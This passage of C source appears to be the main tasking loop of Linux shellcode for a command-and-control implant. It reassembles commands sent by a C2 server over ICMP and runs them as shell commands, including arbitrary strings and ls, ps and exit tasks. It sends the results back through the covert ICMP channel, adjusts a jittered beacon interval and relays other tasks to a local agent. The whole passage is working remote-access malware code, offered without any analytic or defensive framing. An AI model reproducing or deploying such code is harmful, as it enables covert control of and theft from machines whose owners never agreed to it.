                            0, new_cap, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
                        if ((long)new_buf < 0) break;
                        sc_main_memcpy(new_buf, tasking_reasm_buf, tasking_reasm_len);
                        sys_munmap(tasking_reasm_buf, tasking_reasm_cap);
                        tasking_reasm_buf = new_buf;
                        tasking_reasm_cap = new_cap;
                    }
                    sc_main_memcpy(tasking_reasm_buf + tasking_reasm_len,
                                   server_pkt.payload, server_pkt.payload_len);
                    tasking_reasm_len += server_pkt.payload_len;
                }

                if (server_pkt.flags & SC_FLAG_LAST_FRAG) {
                    cmd_payload = tasking_reasm_buf;
                    cmd_payload_len = tasking_reasm_len;
                } else {
                    frag_continuation = 1;
                    continue;
                }
            }

            /*
             * Execute the command directly in the shellcode.
             *
             * The DEF agent on Linux has a broken FIFO IPC response path:
             * its reader thread reads messages but never writes responses,
             * and the main thread is stuck in pthread_join. Delivering via
             * ipc_deliver_server_data results in the command being read and
             * silently discarded with no execution or result.
             *
             * Instead, parse the command TLV, execute it via fork/execve,
             * and build the 0x84 SRV_RESULT_ROOT TLV directly.
             */
            if (cmd_payload && cmd_payload_len > 0) {
                uint32_t cmd_id = 0;
                uint32_t type_code = 0;
                const uint8_t *cmd_str = 0;
                uint32_t cmd_str_len = 0;

                if (parse_cmd_payload(cmd_payload, cmd_payload_len,
                                      &cmd_id, &type_code,
                                      &cmd_str, &cmd_str_len) == 0) {

                    uint8_t *output = 0;
                    uint32_t output_len = 0;
                    int exec_ret = -1;

                    switch (type_code) {
                    case CMD_TYPE_EXEC: {
                        /* Shell command: [SHELL] -c "actual command" */
                        if (cmd_str && cmd_str_len > 0)
                            exec_ret = exec_shell_cmd(cmd_str, cmd_str_len,
                                                       &output, &output_len);
                        break;
                    }
                    case CMD_TYPE_CD: {
                        /* CD: server handles workingDir update, just return success.
                         * Return the path so the result parser sees something. */
                        if (cmd_str && cmd_str_len > 0) {
                            output_len = cmd_str_len;
                            output = (uint8_t *)sys_mmap(0, output_len + 1,
                                PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
                            if ((long)output > 0) {
                                sc_main_memcpy(output, cmd_str, cmd_str_len);
                                exec_ret = 0;
                            }
                        } else {
                            exec_ret = 0;
                            output_len = 0;
                        }
                        break;
                    }
                    case CMD_TYPE_LS: {
                        /* LS: construct "ls -la <path>/" and execute */
                        const char *dir = ".";
                        uint32_t dir_len = 1;
                        if (cmd_str && cmd_str_len > 0) {
                            dir = (const char *)cmd_str;
                            dir_len = cmd_str_len;
                        }
                        /* Build: "ls -la <dir>/" */
                        uint32_t ls_cmd_len = 6 + dir_len + 1; /* "ls -la " + dir + "/" */
                        uint8_t ls_buf[512];
                        uint32_t lp = 0;
                        ls_buf[lp++] = 'l'; ls_buf[lp++] = 's'; ls_buf[lp++] = ' ';
                        ls_buf[lp++] = '-'; ls_buf[lp++] = 'l'; ls_buf[lp++] = 'a';
                        ls_buf[lp++] = ' ';
                        for (uint32_t i = 0; i < dir_len && lp < 500; i++)
                            ls_buf[lp++] = ((const uint8_t *)dir)[i];
                        /* Trailing slash for symlinks */
                        if (lp > 0 && ls_buf[lp-1] != '/')
                            ls_buf[lp++] = '/';
                        exec_ret = exec_shell_cmd(ls_buf, lp, &output, &output_len);
                        (void)ls_cmd_len;
                        break;
                    }
                    case CMD_TYPE_PS: {
                        /* PS: run "ps aux" */
                        const uint8_t ps_cmd[] = "ps aux";
                        exec_ret = exec_shell_cmd(ps_cmd, 6, &output, &output_len);
                        break;
                    }
                    case CMD_TYPE_DIE: {
                        /* DIE: send success result then exit */
                        exec_ret = 0;
                        output_len = 0;
                        break;
                    }
                    default: {
                        /* Unknown type — try to execute command string as-is */
                        if (cmd_str && cmd_str_len > 0)
                            exec_ret = exec_shell_cmd(cmd_str, cmd_str_len,
                                                       &output, &output_len);
                        break;
                    }
                    }

                    /* Build the 0x84 result TLV */
                    uint8_t *result_buf = 0;
                    uint32_t result_len = 0;
                    if (exec_ret >= 0 &&
                        build_result_tlv(cmd_id, output, output_len,
                                         exec_ret == 0 ? 1 : 0,
                                         &result_buf, &result_len) > 0
                        && result_buf) {
                        /* Send result back to C2 server via ICMP */
                        send_fragmented(&session, &icmp, SC_MSG_RESULT,
                                        result_buf, result_len);
                        sys_munmap(result_buf, result_len < 256 ? 256 : result_len);
                    }

                    if (output)
                        sys_munmap(output, output_len > 0 ? output_len : 1);

                    /* Handle DIE: exit after sending result */
                    if (type_code == CMD_TYPE_DIE) {
                        icmp_transport_close(&icmp);
                        ipc_close(&ipc);
                        sys_exit(0);
                    }
                } else {
                    /* Native format failed — try ICMP plugin custom TLV format
                     * (root 0x90 with string-typed commands like "http-sleep") */
                    uint32_t custom_cmd_id = 0;
                    const uint8_t *ctype_str = 0; uint32_t ctype_str_len = 0;
                    const uint8_t *cdata_str = 0; uint32_t cdata_str_len = 0;

                    if (parse_icmp_custom_cmd(cmd_payload, cmd_payload_len,
                            &custom_cmd_id, &ctype_str, &ctype_str_len,
                            &cdata_str, &cdata_str_len) == 0) {

                        int handled = 0;

                        /* "http-sleep": update beacon interval.
                         * Data format: "sleepMs|randomMs" (e.g. "10000|5000") */
                        if (sc_streq(ctype_str, ctype_str_len, "http-sleep", 10)) {
                            uint32_t new_min = 0, new_random = 0;
                            uint32_t i = 0;
                            while (i < cdata_str_len && cdata_str[i] >= '0' && cdata_str[i] <= '9') {
                                new_min = new_min * 10 + (cdata_str[i] - '0'); i++;
                            }
                            if (i < cdata_str_len && cdata_str[i] == '|') i++;
                            while (i < cdata_str_len && cdata_str[i] >= '0' && cdata_str[i] <= '9') {
                                new_random = new_random * 10 + (cdata_str[i] - '0'); i++;
                            }
                            /* Values from Java plugin are already in ms */
                            if (new_min > 0) {
                                config.beacon_min_ms = new_min;
                                config.beacon_max_ms = new_min + new_random;
                            }
                            handled = 1;
                        }

                        /* "http-sleep-until": acknowledge but let CONFIG_UPDATE
                         * handle the actual timing change */
                        if (sc_streq(ctype_str, ctype_str_len, "http-sleep-until", 16))
                            handled = 1;

                        if (handled) {
                            /* Send success result back to C2 */
                            uint8_t *result_buf = 0;
                            uint32_t result_len = 0;
                            if (build_result_tlv(custom_cmd_id, 0, 0, 1,
                                    &result_buf, &result_len) > 0 && result_buf) {
                                send_fragmented(&session, &icmp, SC_MSG_RESULT,
                                                result_buf, result_len);
                                sys_munmap(result_buf, result_len < 256 ? 256 : result_len);
                            }
                        } else {
                            /* Unknown custom command — deliver to DEF agent */
                            ipc_deliver_server_data(&ipc, cmd_payload, cmd_payload_len);
                        }
                    } else {
                        /* Not parseable in either format — deliver to DEF agent */
                        ipc_deliver_server_data(&ipc, cmd_payload, cmd_payload_len);
                    }
                }
                task_delivered = 1;
            }

            /* Free reassembly buffer if we used it */
            if (tasking_reasm_buf) {
                sys_munmap(tasking_reasm_buf, tasking_reasm_cap);
                tasking_reasm_buf = 0;
                tasking_reasm_len = 0;
                tasking_reasm_cap = 0;
            }
        }

        /* ── Lightweight IPC keepalive ───────────────────────── */
        /*
         * Results from shell commands are sent directly via exec_shell_cmd.
         * We still do a single IPC keepalive so the DEF agent's reader
         * thread sees periodic traffic (prevents potential FIFO close).
         */
        {
            uint8_t *result_data = 0;
            uint32_t result_len = 0;
            ipc_request_result(&ipc, &result_data, &result_len);
            if (result_data && result_len > 0) {
                /* Handle if DEF agent ever starts sending results */
                send_fragmented(&session, &icmp, SC_MSG_RESULT,
                                result_data, result_len);
            }
            if (result_data) sys_munmap(result_data, result_len);
        }

        /* ── Beacon sleep ────────────────────────────────────── */
        sys_sleep_ms(jittered_sleep_ms(&config));
    }

    icmp_transport_close(&icmp);
    ipc_close(&ipc);
}
